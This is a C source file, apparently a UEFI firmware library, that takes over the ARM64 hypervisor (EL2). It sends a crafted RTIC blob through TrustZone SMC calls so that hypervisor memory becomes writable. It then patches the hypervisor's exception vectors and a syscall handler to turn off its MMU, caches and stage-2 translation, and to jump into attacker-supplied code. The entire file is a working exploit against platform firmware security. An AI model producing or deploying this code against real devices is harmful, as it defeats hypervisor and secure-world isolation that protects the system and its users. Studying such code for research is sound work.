/**
  SPDX-License-Identifier: BSD-2-Clause-Patent
**/
#include <Library/TakeOverEL2Lib.h>
#include <Library/CacheMaintenanceLib.h>
#include <Library/BaseMemoryLib.h>
#include <Library/ArmLib.h>
#include <Library/ArmSmcLib.h>
#include <Library/AssemblyUtilsLib.h>
#include <Library/TimerLib.h>

#include <Protocol/scm_sip_interface.h>

#define RTIC_NOTIFY_DTB_ADDRESS TZ_SYSCALL_CREATE_SMC_ID (TZ_OWNER_SIP, 25, 0x1)
#define RTIC_NOTIFY_DTB_ADDRESS_PARAM_ID TZ_SYSCALL_CREATE_PARAM_ID_3 (TZ_SYSCALL_PARAM_TYPE_VAL, TZ_SYSCALL_PARAM_TYPE_BUF_RO, TZ_SYSCALL_PARAM_TYPE_VAL)

#define RTIC_PROTECT_HLOS_MEM TZ_SYSCALL_CREATE_SMC_ID (TZ_OWNER_SIP, 25, 0x4)

#define PSCI_CPU_OFF 0x84000002
#define PSCI_CPU_ON_AARCH64 0xC4000003

typedef struct {
  UINT64 VirtualAddress;
  UINT64 DataOffset;
  UINT32 Size;
  CHAR8 Unknown[32];
} RTIC_DT_BLOB;

typedef struct {
  UINT32 Offset;
  UINT32 Size;
} RTIC_MP_FEATURE;

typedef struct {
  CHAR8 Banner[24];
  UINT32 Magic;
  CHAR8 Unknown1[540];
  UINT64 BannerVirtualAddress;
  CHAR8 Unknown2[40];
  UINT64 KernelSize;
  UINT32 Checkable;
  CHAR8 Unknown3[252];
  RTIC_MP_FEATURE Features[7];
  CHAR8 Unknown4[8];
} RTIC_MP_BLOB;

typedef struct {
  CHAR8 Name[24];
  UINT64 Address;
  UINT32 Size;
  UINT32 Attributes;
  CHAR8 Unknown[32];
} RTIC_MP_RO_SECTION;

static UINT64 mStatus = 0;
static EFI_PHYSICAL_ADDRESS mHypervisorBase = 0;
static UINTN mHypervisorSize = 0;

VOID
SecondaryEntryPoint (VOID);

VOID
_ModuleEntryPoint (VOID);

RTIC_DT_BLOB*
BuildRticBlob (VOID)
{
  RTIC_DT_BLOB* DtBlob = (RTIC_DT_BLOB*)0x8A000000;
  RTIC_MP_BLOB* MpBlob = (RTIC_MP_BLOB*)0x8A001000;
  RTIC_MP_RO_SECTION* RoSection = (VOID*)MpBlob + sizeof(RTIC_MP_BLOB);
  UINT64 Offset = (UINT64)MpBlob - mHypervisorBase;

  SetMem(DtBlob, sizeof(RTIC_DT_BLOB), 0);
  SetMem(MpBlob, sizeof(RTIC_MP_BLOB) + sizeof(RTIC_MP_RO_SECTION), 0);

  DtBlob->VirtualAddress = Offset;
  DtBlob->DataOffset = Offset;
  DtBlob->Size = 0x1000;

  AsciiStrCpyS(MpBlob->Banner, sizeof(MpBlob->Banner), "--==!!!RTIC MP!!!==--");
  MpBlob->Magic = 0x1E;
  MpBlob->BannerVirtualAddress = Offset + 56;
  MpBlob->KernelSize = 0x1000;
  MpBlob->Checkable = TRUE;

  MpBlob->Features[3].Offset = (UINT64)RoSection - (UINT64)MpBlob;
  MpBlob->Features[3].Size = sizeof(RTIC_MP_RO_SECTION);

  RoSection->Address = 0;
  RoSection->Size = 0x1000;
  RoSection->Attributes = 0;

  WriteBackInvalidateDataCacheRange(DtBlob, EFI_PAGE_SIZE);
  WriteBackInvalidateDataCacheRange(MpBlob, EFI_PAGE_SIZE);

  return DtBlob;
}

VOID
PatchHyp ()
{
  ARM_SMC_ARGS Args = { 0 };
  EFI_PHYSICAL_ADDRESS VectorTable = 0;
  EFI_PHYSICAL_ADDRESS SyscallFunction = 0;

  for (EFI_PHYSICAL_ADDRESS Current = mHypervisorBase; Current < mHypervisorBase + mHypervisorSize; Current += ARM64_INSTRUCTION_LENGTH)
  {
    UINT32 Instruction = ARM64_INSTRUCTION (Current);

    if (VectorTable == 0) {
      // Find msr vbar_el2, x? Instruction
      if ((Instruction & ~0x1F) == 0xD51CC000) {
        EFI_PHYSICAL_ADDRESS InstructionAddr = Current - ARM64_TOTAL_INSTRUCTION_LENGTH (1);
        Instruction = ARM64_INSTRUCTION (InstructionAddr);

        // Find LDR instruction
        if ((Instruction & 0xFF000000) != 0x58000000) {
          continue;
        }

        // Extract IMM19 from LDR instruction
        INT32 Imm19 = (INT32)((Instruction >> 5) & 0x7FFFF);
        if ((Imm19 & (1 << 18)) != 0) {
          Imm19 -= (1 << 19);
        }

        EFI_PHYSICAL_ADDRESS VectorTablePointer = (EFI_PHYSICAL_ADDRESS)(((INT64)Imm19 * ARM64_INSTRUCTION_LENGTH) + (INT64)InstructionAddr);
        VectorTable = ((EFI_PHYSICAL_ADDRESS)*(UINT32*)(VectorTablePointer + 4) << 32) | (EFI_PHYSICAL_ADDRESS)*(UINT32*)VectorTablePointer;
      }
    }

    if (SyscallFunction == 0) {
      // Find SVC is Available syscall
      if (*(UINT32*)Current == 0x2000601 && *(UINT32*)(Current + 4) == 0x1 && *(UINT32*)(Current + 8) == 0) {
        SyscallFunction += Current + 0xC;
      }
    }

    if (VectorTable != 0 && SyscallFunction != 0) {
      break;
    }
  }

  if (VectorTable == 0 || SyscallFunction == 0) {
    mStatus = -1;
    goto Exit;
  }

  *(UINT32*)(SyscallFunction + 0) = (VectorTable + ARM64_TOTAL_INSTRUCTION_LENGTH (1)) & 0xFFFFFFFF;
  *(UINT32*)(SyscallFunction + 4) = (VectorTable + ARM64_TOTAL_INSTRUCTION_LENGTH (1)) >> 32;

  ARM64_INSTRUCTION (VectorTable + ARM64_TOTAL_INSTRUCTION_LENGTH (1)) = 0xd53c1010; // mrs x16, sctlr_el2
  ARM64_INSTRUCTION (VectorTable + ARM64_TOTAL_INSTRUCTION_LENGTH (2)) = 0x927ffa10; // bic x16, x16, #(1 << 0)
  ARM64_INSTRUCTION (VectorTable + ARM64_TOTAL_INSTRUCTION_LENGTH (3)) = 0x927dfa10; // bic x16, x16, #(1 << 2)
  ARM64_INSTRUCTION (VectorTable + ARM64_TOTAL_INSTRUCTION_LENGTH (4)) = 0x9273fa10; // bic x16, x16, #(1 << 12)
  ARM64_INSTRUCTION (VectorTable + ARM64_TOTAL_INSTRUCTION_LENGTH (5)) = 0xd51c1010; // msr sctlr_el2, x16
  ARM64_INSTRUCTION (VectorTable + ARM64_TOTAL_INSTRUCTION_LENGTH (6)) = 0xd5033fdf; // isb
  ARM64_INSTRUCTION (VectorTable + ARM64_TOTAL_INSTRUCTION_LENGTH (7)) = 0xd61f0000; // br  x0

  WriteBackInvalidateDataCacheRange ((VOID*)mHypervisorBase, mHypervisorSize);

  mStatus = 1;

Exit:
  Args.Arg0 = PSCI_CPU_OFF;
  ArmCallSmc(&Args);
}

EFI_STATUS
TakeOverEL2 (EFI_PHYSICAL_ADDRESS HypervisorBase, UINTN HypervisorSize)
{
  ARM_SMC_ARGS Args = { 0 };
  RTIC_DT_BLOB *DtBlob;

  if (ArmReadCurrentEL () != AARCH64_EL1) {
    return EFI_UNSUPPORTED;
  }

  mHypervisorBase = HypervisorBase;
  mHypervisorSize = HypervisorSize;

  DtBlob = BuildRticBlob();
  if (DtBlob == NULL) {
    return EFI_INVALID_PARAMETER;
  }

  Args.Arg0 = RTIC_NOTIFY_DTB_ADDRESS;
  Args.Arg1 = RTIC_NOTIFY_DTB_ADDRESS_PARAM_ID;
  Args.Arg2 = mHypervisorBase;
  Args.Arg3 = (UINT64)DtBlob;
  Args.Arg4 = sizeof(RTIC_DT_BLOB);
  ArmCallSmc(&Args);
  if (Args.Arg1) {
    return EFI_DEVICE_ERROR;
  }

  Args.Arg0 = RTIC_PROTECT_HLOS_MEM;
  Args.Arg1 = 0;
  Args.Arg2 = 0;
  Args.Arg3 = 0;
  Args.Arg4 = 0;
  ArmCallSmc(&Args);
  if (Args.Arg1) {
    return EFI_DEVICE_ERROR;
  }

  __asm__ volatile (
    "ldp x0, x1, [%0]\n"
    "stp x0, x1, [%0]\n"
    :
    : "r" ((UINT64)mHypervisorBase)
    : "x0", "x1", "memory"
  );

  for (EFI_PHYSICAL_ADDRESS Current = mHypervisorBase; Current < mHypervisorBase + EFI_PAGE_SIZE; Current += ARM64_INSTRUCTION_LENGTH)
  {
    // Find ERET Instruction
    if (ARM64_INSTRUCTION (Current) == 0xD69F03E0) {

      // Disable HCR_EL2.VM before switching to EL1
      ARM64_INSTRUCTION (Current - ARM64_TOTAL_INSTRUCTION_LENGTH (4)) = 0xd53c1110; // mrs x16, hcr_el2
      ARM64_INSTRUCTION (Current - ARM64_TOTAL_INSTRUCTION_LENGTH (3)) = 0x927ffa10; // bic x16, x16, #(1 << 0)
      ARM64_INSTRUCTION (Current - ARM64_TOTAL_INSTRUCTION_LENGTH (2)) = 0xd51c1110; // msr hcr_el2, x16
      ARM64_INSTRUCTION (Current - ARM64_TOTAL_INSTRUCTION_LENGTH (1)) = 0xd5033fdf; // isb
      break;
    }
  }

  WriteBackInvalidateDataCacheRange ((VOID*)mHypervisorBase, EFI_PAGE_SIZE);

  Args.Arg0 = PSCI_CPU_ON_AARCH64;
  Args.Arg1 = 0x100;
  Args.Arg2 = (UINTN)SecondaryEntryPoint;
  Args.Arg3 = 0;
  Args.Arg4 = 0;
  ArmCallSmc(&Args);
  if (Args.Arg0) {
    return EFI_DEVICE_ERROR;
  }

  while (mStatus == 0) {
    MicroSecondDelay(100);
  }

  if (mStatus < 0) {
    return EFI_UNSUPPORTED;
  }

  Args.Arg0 = TZ_INFO_IS_SVC_AVAILABLE_ID;
  Args.Arg1 = TZ_INFO_IS_SVC_AVAILABLE_ID_PARAM_ID;
  Args.Arg2 = (UINTN)_ModuleEntryPoint;
  Args.Arg3 = 0;
  Args.Arg4 = 0;
  ArmCallSmc(&Args);

  return EFI_SUCCESS;
}